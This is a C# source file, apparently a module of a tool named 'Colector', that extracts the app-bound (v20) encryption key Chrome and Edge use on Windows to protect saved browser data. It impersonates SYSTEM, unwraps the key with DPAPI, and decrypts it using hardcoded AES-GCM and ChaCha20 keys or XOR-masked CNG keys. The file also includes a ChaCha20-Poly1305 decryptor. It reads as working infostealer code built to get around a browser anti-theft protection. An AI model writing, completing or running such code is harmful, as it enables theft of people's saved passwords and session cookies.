using System;
using System.Collections.Generic;
using System.Runtime.InteropServices;
using System.Text;

namespace Colector
{
    // The "app-bound" key (v20) for Chrome/Edge 127+ on Windows 10/11
    public static class AppBound
    {
        [DllImport("ncrypt.dll", CharSet = CharSet.Unicode)] static extern int NCryptOpenStorageProvider(out IntPtr hProv, string name, int flags);
        [DllImport("ncrypt.dll", CharSet = CharSet.Unicode)] static extern int NCryptOpenKey(IntPtr hProv, out IntPtr hKey, string name, int legacy, int flags);
        [DllImport("ncrypt.dll")] static extern int NCryptDecrypt(IntPtr hKey, byte[] input, int cbInput, IntPtr padInfo, byte[] output, int cbOutput, out int result, int flags);
        [DllImport("ncrypt.dll")] static extern int NCryptFreeObject(IntPtr h);

        static readonly byte[] AES_KEY_FLAG1 = Util.HexToBytes("B31C6E241AC846728DA9C1FAC4936651CFFB944D143AB816276BCC6DA0284787");
        static readonly byte[] XOR_FLAG3 = Util.HexToBytes("CCF8A1CEC56605B8517552BA1A2D061C03A29E90274FB2FCF59BA4B75C392390");
        static readonly byte[] XOR_FLAG4 = Util.HexToBytes("208A6DA7114A44E6B463114BD9DA397E939ADEFEDBF4588117926B0F2C503158");

        static byte[] NcryptDecrypt(string keyName, byte[] data)
        {
            IntPtr hProv, hKey;
            int st = NCryptOpenStorageProvider(out hProv, "Microsoft Software Key Storage Provider", 0);
            if (st != 0) throw new Exception("NCryptOpenStorageProvider " + st);
            try
            {
                st = NCryptOpenKey(hProv, out hKey, keyName, 0, 0);
                if (st != 0) throw new Exception("NCryptOpenKey(" + keyName + ") " + st);
                try
                {
                    int n;
                    st = NCryptDecrypt(hKey, data, data.Length, IntPtr.Zero, null, 0, out n, 0x40);
                    if (st != 0) throw new Exception("NCryptDecrypt(size) " + st);
                    var outBuf = new byte[n];
                    st = NCryptDecrypt(hKey, data, data.Length, IntPtr.Zero, outBuf, n, out n, 0x40);
                    if (st != 0) throw new Exception("NCryptDecrypt " + st);
                    var res = new byte[n];
                    Array.Copy(outBuf, res, n);
                    return res;
                }
                finally { NCryptFreeObject(hKey); }
            }
            finally { NCryptFreeObject(hProv); }
        }

        // appBoundB64 = value from Local State (os_crypt.app_bound_encrypted_key)
        // returns the 32-byte key used for "v20" values, or null; info = reason
        public static byte[] GetKey(string appBoundB64, out string info)
        {
            info = "";
            try
            {
                var raw = Convert.FromBase64String(appBoundB64);
                int off = 0;
                if (raw.Length > 4 && raw[0] == 'A' && raw[1] == 'P' && raw[2] == 'P' && raw[3] == 'B') off = 4;
                var blob = new byte[raw.Length - off];
                Array.Copy(raw, off, blob, 0, blob.Length);

                byte[] sysDec;
                using (var sc = new SysCtx())
                {
                    if (!sc.Impersonate()) { info = "cannot impersonate SYSTEM: " + sc.Error; return null; }
                    try { sysDec = Dpapi.Unprotect(blob); }
                    finally { sc.Revert(); }
                }
                var userDec = Dpapi.Unprotect(sysDec);   // contextul utilizatorului curent

                int headerLen = BitConverter.ToInt32(userDec, 0);
                int p = 4 + headerLen;
                int contentLen = BitConverter.ToInt32(userDec, p); p += 4;
                var content = new byte[contentLen];
                Array.Copy(userDec, p, content, 0, contentLen);

                // Edge / builds without PostProcessData: the content IS the 32-byte key
                if (contentLen == 32)
                {
                    info = "direct key (32 bytes)";
                    return content;
                }

                int flag = content[0];
                p = 1;
                if (flag == 1)
                {
                    var iv = new byte[12]; Array.Copy(content, p, iv, 0, 12);
                    var ct = new byte[32]; Array.Copy(content, p + 12, ct, 0, 32);
                    var tag = new byte[16]; Array.Copy(content, p + 44, tag, 0, 16);
                    info = "flag=1 (AES-GCM, hardcoded key)";
                    return Gcm.Decrypt(AES_KEY_FLAG1, iv, ct, tag);
                }
                if (flag == 2)
                {
                    var iv = new byte[12]; Array.Copy(content, p, iv, 0, 12);
                    var ct = new byte[32]; Array.Copy(content, p + 12, ct, 0, 32);
                    var tag = new byte[16]; Array.Copy(content, p + 44, tag, 0, 16);
                    var ck = Util.HexToBytes("E98F37D7F4E1FA433D19304DC2258042090E2D1D7EEA7670D41F738D08729660");
                    info = "flag=2 (ChaCha20-Poly1305)";
                    return ChaChaPoly.Decrypt(ck, iv, ct, tag);
                }
                if (flag == 3 || flag == 4)
                {
                    var encKey = new byte[32]; Array.Copy(content, p, encKey, 0, 32);
                    var iv = new byte[12]; Array.Copy(content, p + 32, iv, 0, 12);
                    var ct = new byte[32]; Array.Copy(content, p + 44, ct, 0, 32);
                    var tag = new byte[16]; Array.Copy(content, p + 76, tag, 0, 16);
                    string[] names = flag == 3
                        ? new[] { "Google Chromekey1", "Microsoft Edgekey1", "Chromekey1" }
                        : new[] { "Google Chromekey2", "Microsoft Edgekey2", "Chromekey2" };
                    byte[] xor = flag == 3 ? XOR_FLAG3 : XOR_FLAG4;
                    Exception last = null;
                    using (var sc = new SysCtx())
                    {
                        if (!sc.Impersonate()) { info = "cannot impersonate SYSTEM: " + sc.Error; return null; }
                        try
                        {
                            foreach (var nm in names)
                            {
                                try
                                {
                                    var dk = NcryptDecrypt(nm, encKey);
                                    var key = new byte[dk.Length];
                                    for (int i = 0; i < dk.Length; i++) key[i] = (byte)(dk[i] ^ xor[i % xor.Length]);
                                    info = "flag=" + flag + " (CNG " + nm + ")";
                                    return Gcm.Decrypt(key, iv, ct, tag);
                                }
                                catch (Exception e) { last = e; }
                            }
                        }
                        finally { sc.Revert(); }
                    }
                    info = "flag=" + flag + " but no CNG key worked (" + (last != null ? last.Message : "") + ")";
                    return null;
                }
                info = "unknown flag: " + flag;
                return null;
            }
            catch (Exception e) { info = "error: " + e.Message; return null; }
        }
    }

    // ChaCha20-Poly1305 (RFC 8439) - used by flag=2 of the app-bound key
    public static class ChaChaPoly
    {
        static uint RotL(uint v, int n) { return (v << n) | (v >> (32 - n)); }

        static void Quarter(uint[] x, int a, int b, int c, int d)
        {
            x[a] += x[b]; x[d] = RotL(x[d] ^ x[a], 16);
            x[c] += x[d]; x[b] = RotL(x[b] ^ x[c], 12);
            x[a] += x[b]; x[d] = RotL(x[d] ^ x[a], 8);
            x[c] += x[d]; x[b] = RotL(x[b] ^ x[c], 7);
        }

        static byte[] Block(byte[] key, byte[] nonce, uint counter)
        {
            uint[] st = new uint[16];
            st[0] = 0x61707865; st[1] = 0x3320646e; st[2] = 0x79622d32; st[3] = 0x6b206574;
            for (int i = 0; i < 8; i++) st[4 + i] = BitConverter.ToUInt32(key, i * 4);
            st[12] = counter;
            for (int i = 0; i < 3; i++) st[13 + i] = BitConverter.ToUInt32(nonce, i * 4);
            uint[] w = (uint[])st.Clone();
            for (int i = 0; i < 10; i++)
            {
                Quarter(w, 0, 4, 8, 12); Quarter(w, 1, 5, 9, 13); Quarter(w, 2, 6, 10, 14); Quarter(w, 3, 7, 11, 15);
                Quarter(w, 0, 5, 10, 15); Quarter(w, 1, 6, 11, 12); Quarter(w, 2, 7, 8, 13); Quarter(w, 3, 4, 9, 14);
            }
            var res = new byte[64];
            for (int i = 0; i < 16; i++) Array.Copy(BitConverter.GetBytes(w[i] + st[i]), 0, res, i * 4, 4);
            return res;
        }

        static byte[] Poly1305(byte[] key32, byte[] msg)
        {
            byte[] r = new byte[16]; Array.Copy(key32, 0, r, 0, 16);
            r[3] &= 15; r[7] &= 15; r[11] &= 15; r[15] &= 15; r[4] &= 252; r[8] &= 252; r[12] &= 252;
            byte[] s = new byte[16]; Array.Copy(key32, 16, s, 0, 16);
            var acc = new System.Numerics.BigInteger(0);
            var rr = new System.Numerics.BigInteger(r);
            var prime = System.Numerics.BigInteger.Pow(2, 130) - 5;
            var ss = new System.Numerics.BigInteger(s);
            for (int i = 0; i < msg.Length; i += 16)
            {
                int len = Math.Min(16, msg.Length - i);
                var blk = new byte[len + 1];
                Array.Copy(msg, i, blk, 0, len);
                blk[len] = 1;
                acc = (acc + new System.Numerics.BigInteger(blk)) * rr % prime;
            }
            var tag = (acc + ss) % System.Numerics.BigInteger.Pow(2, 128);
            var tb = tag.ToByteArray();  // little-endian
            var res = new byte[16];
            for (int i = 0; i < 16 && i < tb.Length; i++) res[i] = tb[i];
            return res;
        }

        public static byte[] Decrypt(byte[] key, byte[] nonce, byte[] ct, byte[] tag)
        {
            var otk = Block(key, nonce, 0);
            var oneTime = new byte[32]; Array.Copy(otk, 0, oneTime, 0, 32);
            // authenticated message: aad(0) || pad || ct || pad || len(aad) || len(ct)
            var msg = new List<byte>(); msg.AddRange(ct);
            while (msg.Count % 16 != 0) msg.Add(0);
            var lenb = BitConverter.GetBytes((ulong)0); msg.AddRange(lenb);
            msg.AddRange(BitConverter.GetBytes((ulong)ct.Length));
            var calcTag = Poly1305(oneTime, msg.ToArray());
            for (int i = 0; i < 16; i++) if (calcTag[i] != tag[i]) throw new Exception("tag Poly1305 invalid");
            var res = new byte[ct.Length];
            int blocks = (ct.Length + 63) / 64;
            for (int b = 0; b < blocks; b++)
            {
                var ks = Block(key, nonce, (uint)(b + 1));
                for (int i = 0; i < 64 && b * 64 + i < ct.Length; i++) res[b * 64 + i] = (byte)(ct[b * 64 + i] ^ ks[i]);
            }
            return res;
        }
    }
}
